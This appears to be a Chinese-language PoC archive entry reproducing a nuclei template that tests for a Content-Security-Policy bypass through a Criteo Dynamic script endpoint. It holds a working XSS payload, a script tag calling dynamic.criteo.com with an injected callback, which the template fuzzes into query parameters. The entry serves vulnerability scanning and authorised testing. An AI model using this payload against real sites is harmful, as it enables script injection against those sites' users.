---
title: 'criteo-dynamic-csp-bypass: Content-Security-Policy Bypass - Criteo Dynamic'
cve: ''
severity: 中危
type: ''
vendor: ''
product: criteo dynamic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-dynamic-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/dPJ0sxCVpyw48kFuSnOAekRNWLp8ERWwP_9PH1AknBoKmp9mpjBi6rV7PGMVx_eEwgun4brpeIG-GwzJjdwFiFaE6UBfft6E5f3aMKIxjPPOLrlMPDkE
references:
- https://s4e.io/tools/criteo-dynamic-content-security-policy-bypass-scanner
- https://s4e.io/tools/criteo-cas-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# criteo-dynamic-csp-bypass: Content-Security-Policy Bypass - Criteo Dynamic

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dPJ0sxCVpyw48kFuSnOAekRNWLp8ERWwP_9PH1AknBoKmp9mpjBi6rV7PGMVx_eEwgun4brpeIG-GwzJjdwFiFaE6UBfft6E5f3aMKIxjPPOLrlMPDkE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：criteo dynamic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: criteo-dynamic-csp-bypass

info:
  name: Content-Security-Policy Bypass - Criteo Dynamic
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,criteo-dynamic,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "criteo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: criteo_dynamic_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://dynamic.criteo.com/js/ld/s2s.js?p=1&c=1&j=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "criteo_dynamic_csp_xss == true"
# digest: 4b0a00483046022100bdcf869ed3c85e6d80afdb5a719700c3a3428d2953c2378256f2dab295b33639022100abb8f5f461e147c87ad5074ec825ca6983d6e3d4e05dfbcf86f99c9fac83c8e9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_criteo-dynamic-csp-bypass-content-security-policy-bypass-criteo-dynamic.yaml`](../../pocs/2025/2025_criteo-dynamic-csp-bypass-content-security-policy-bypass-criteo-dynamic.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-dynamic-csp-bypass.yaml
- https://s4e.io/tools/criteo-dynamic-content-security-policy-bypass-scanner
- https://s4e.io/tools/criteo-cas-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
